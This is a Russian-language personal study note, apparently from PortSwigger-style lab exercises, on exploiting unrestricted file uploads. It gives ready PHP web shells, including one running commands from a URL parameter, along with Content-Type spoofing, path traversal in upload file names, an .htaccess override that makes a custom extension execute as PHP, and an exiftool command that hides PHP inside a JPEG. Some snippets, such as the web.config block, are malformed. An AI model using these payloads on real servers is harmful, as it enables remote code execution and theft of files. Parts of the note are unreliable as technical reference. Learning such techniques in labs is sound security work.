---
tags:
theme:
create note: "2026-07-15"
---
# Как веб-серверы обрабатывают запросы к статическим файлам?
---

`GET /uploads/avatar.jpg`, если серв видит, что я загружаю:
- .jpg или .png — это картинка. Просто отдай её браузеру.
- .html — это текст. Просто отдай.
- .php или .aspx — **ОПАСНО!** Это скрипт. Его нельзя просто отдавать, его надо сначала **запустить**.
Он опирается на MIME-mappings таблицу

**Другие варианты:**
- Сервер видит расширение .jpg, понимает, что это статика. Он берет файл с диска и пересылает его тебе «как есть»
- **RCE** - есил я загрузил в .php какой-то шел - то серв может это исполнить, поскольку php - это код и он запустит интерпретатор
- Если .php был криво настроен, он может не запускать проверку а сразу выдать весь код сайта
- `Content-Type: image/jpeg`, сюда можно вписать расширения файлов, чтобы интегрировать необходимое мне расширение
	Если ты залил шелл под видом картинки shell.php.jpg, а сервер в ответе пишет Content-Type: text/plain или application/x-httpd-php — значит, твой обман сработал, и сервер воспринимает файл не как картинку, а как код

# Использование неограниченной загрузки файлов для развертывания веб-оболочки.
---

`<?php echo file_get_contents('/path/to/target/file'); ?>
В зависимости от того, что я впишу (допустим `whoami`) - оно сработает и выдаст результат. Более короткая версия:
`<?php echo system($_GET['command']); ?>`

**filename="test.php"** - это то, под каким расширением пытается сохранится файл на серваке
**Content-Type: image/php** - все, что указано в заголовке - сервер этому поверит, но если расширение реальное у картинки

# Exploiting flawed validation of file uploads
---

При смене `Content-Type` на валидный формат (`image/png)`, мы потом после отправки запроса, заходим в наш GET запрос и там меняет ему с `GET /my-account/avatar` -> `GET /files/avatars/test.php`

```
Content-Disposition: form-data; name="avatar"; filename="test.php"
Content-Type: image/png
```

# Preventing file execution in user-accessible directories
---

Так же по прежнему загружаем 
`<?php echo file_get_contents('/home/carlos/secret'); ?>`
Но теперь мы должны указать
`Content-Disposition: form-data; name="avatar"; filename="../exploit.php"`, а если выдает ошибку, нужно попробывать закодировать `filename="..%2fexploit.php"`

# Insufficient blacklisting of dangerous file types
---

Если смена расширения файлов не спасает, можно воспользоватся редактированием настрек `/etc/apache2/apache2.conf` и создать файл `.htaccess`, чтобы записать туда `AddType application/x-httpd-php .abracadabra`

Внутри Windows этот файл заменяется на `web.config`
```
<staticContent> 
	<mimeMap fileExtension=".json" mimeType="application/json" </staticContent>
```

**Итого:**
Суть заключается в том, что мы в `AddType application/x-httpd-php .abracadabra` указывает `.shell` - это то расширение, которое мы загружаем в **Apache**, после этого в
```
Content-Disposition: form-data; name="avatar"; filename="shell.shell"
Content-Type: image/png
```
Можно указывать в `filename` расширение которое мы добавили и выполнять код

# Flawed validation of the file's contents
---

Определенные расширения, имею свое начало байтов, например JPEG имеет `FF D8 FF`

**exiftool** - позволяет интегрировать команду в картинку 
```
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" shell.jpg -o polyglot.php
```

```
<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>
```



